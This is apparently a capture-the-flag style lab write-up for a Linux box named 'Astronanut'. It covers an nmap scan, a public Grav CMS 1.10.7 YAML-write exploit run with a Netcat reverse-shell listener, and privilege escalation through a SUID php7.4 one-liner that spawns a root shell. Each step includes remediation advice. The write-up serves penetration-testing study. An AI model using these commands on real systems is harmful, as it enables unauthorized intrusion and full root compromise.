# Astronanut

## 1. Machine Information
- **Target IP:** `192.168.x.12`
- **OS:** Linux
- **Difficulty:** Intermediate
- **Attack Summary:** Web enumeration exposed `grav-admin/` over HTTP, where an arbitrary YAML write/update flaw in Grav CMS (`49973.py`) enabled initial shell access as `www-data` on `gravity`. Local enumeration identified the SUID binary `/usr/bin/php7.4`, which was leveraged to escalate privileges .
---

## 2. Initial Access

- **Vulnerability Explanation:** Grav CMS `1.10.7` is affected by an arbitrary YAML write/update vulnerability (`EDB-ID: 49973`), allowing unauthenticated or low-privilege remote command execution through scheduler configuration handling on the host (`gravity`) as `www-data`.
- **Vulnerability Fix:** Upgrade Grav CMS to a patched release, restrict administrative/scheduler endpoints from untrusted access, and validate YAML configuration inputs before persistence.
- **Severity:** Critical
- **Steps to reproduce the attack:** Scanned all TCP ports with `nmap`, identified `grav-admin/` on HTTP port `80`, located `49973.py` via `searchsploit`, started a Netcat listener, and ran the exploit script against `http://192.168.x.12/grav-admin/` to obtain a reverse shell as `www-data`.

## 3. Service Enumeration

| IP Address | Ports Open |
| :--- | :--- |
| `192.168.x.12` | TCP: 22, 80 |

```bash
nmap -sV -sC -A -T4 --open -p- 192.168.x.12 -oN nmap-192.168.x.12.txt
```

```text
# Nmap 7.99 scan initiated Tue Oct 20 08:31:43 2026 as: /usr/lib/nmap/nmap --privileged -sV -sC -A -T4 --open -p- -oN nmap-192.168.x.12.txt 192.168.206.12
Nmap scan report for 192.168.206.12
Host is up (0.044s latency).
Not shown: 65533 closed tcp ports (reset)
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.5 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   3072 98:4e:5d:e1:e6:97:29:6f:d9:e0:d4:82:a8:f6:4f:3f (RSA)
|   256 57:23:57:1f:fd:77:06:be:25:66:61:14:6d:ae:5e:98 (ECDSA)
|_  256 c7:9b:aa:d5:a6:33:35:91:34:1e:ef:cf:61:a8:30:1c (ED25519)
80/tcp open  http    Apache httpd 2.4.41
|_http-title: Index of /
| http-ls: Volume /
| SIZE  TIME              FILENAME
| -     2021-03-17 17:46  grav-admin/
|_
|_http-server-header: Apache/2.4.41 (Ubuntu)
Device type: general purpose|router
Running: Linux 5.X, MikroTik RouterOS 7.X
OS CPE: cpe:/o:linux:linux_kernel:5 cpe:/o:mikrotik:routeros:7 cpe:/o:linux:linux_kernel:5.6.3
OS details: Linux 5.0 - 5.14, MikroTik RouterOS 7.2 - 7.5 (Linux 5.6.3)
Network Distance: 4 hops
Service Info: Host: 127.0.0.1; OS: Linux; CPE: cpe:/o:linux:linux_kernel

TRACEROUTE (using port 22/tcp)
HOP RTT      ADDRESS
1   43.37 ms 192.168.45.1
2   43.31 ms 192.168.45.254
3   44.13 ms 192.168.251.1
4   44.27 ms 192.168.206.12

OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
# Nmap done at Tue Oct 20 08:32:11 2026 -- 1 IP address (1 host up) scanned in 28.72 seconds
```

## 4. Initial Access - Grav CMS RCE

1. Search Exploit-DB for Grav CMS modules and identify `GravCMS 1.10.7 - Arbitrary YAML Write/Update (Unauthenticated) (2)` (`php/webapps/49973.py`):
    ```bash
    searchsploit grav cms
    ```
    ![2-searchsploit](./assets/2-searchsploit.png)


2. Edit the `target` IP/URL and Base64-encoded payload (and verify the callback IP/port if needed) in `49973.py`:
    ![edit dile](./assets/3-editfile.png)

3. Start a Netcat listener on the attcker machine and run python file:
    ```bash
    rlwrap nc -lvnp <Port>
    ```
    ```bash
    pyhon3 49973.py
    ```

4. Successfully established a connection to the target machine:
    ![target connection](./assets/4-target-connection.png)


## 5. Privilege Escalation
- **Explanation:** The /usr/bin/php7.4 binary has the SUID bit set, allowing it to run with root privileges. An attacker can exploit this by executing PHP code (posix_setuid(0); system('/bin/sh');) to spawn a shell and elevate privileges from www-data to root.
- **Vulnerability Fix:** Remove the SUID bit from the PHP binary using chmod u-s /usr/bin/php7.4 and restrict elevated execution strictly to required administrative commands.
- **Severity:** Critical
- **Steps to reproduce the attack:** Enumerating SUID binaries, identifying /usr/bin/php7.4 with the SUID bit set, and executing inline PHP code to set the UID to 0 before spawning an interactive root shell.

1.Searching the entire filesystem for regular files with the SUID bit set while suppressing error messages and found /usr/bin/php7.4, which appears to be exploitable
    ```bash
    find / -perm -u=s -type f 2>/dev/null
    ```
    ![suid](./assets/5-suid.png)
2. Exploiting the SUID `php7.4` binary to escalate privileges to `root` via `posix_setuid(0)` and spawning an interactive shell
    ```bash
    /usr/bin/php7.4 -r "posix_setuid(0); system('/bin/sh');"
    ```
    ![root](./assets/6-root.png)

## 6. Post-Exploitation

Proof.txt value:
```bash
cat /root/proof.txt && whoami && hostname && ip addr show
```
![proof](./assets/7-proof.png)



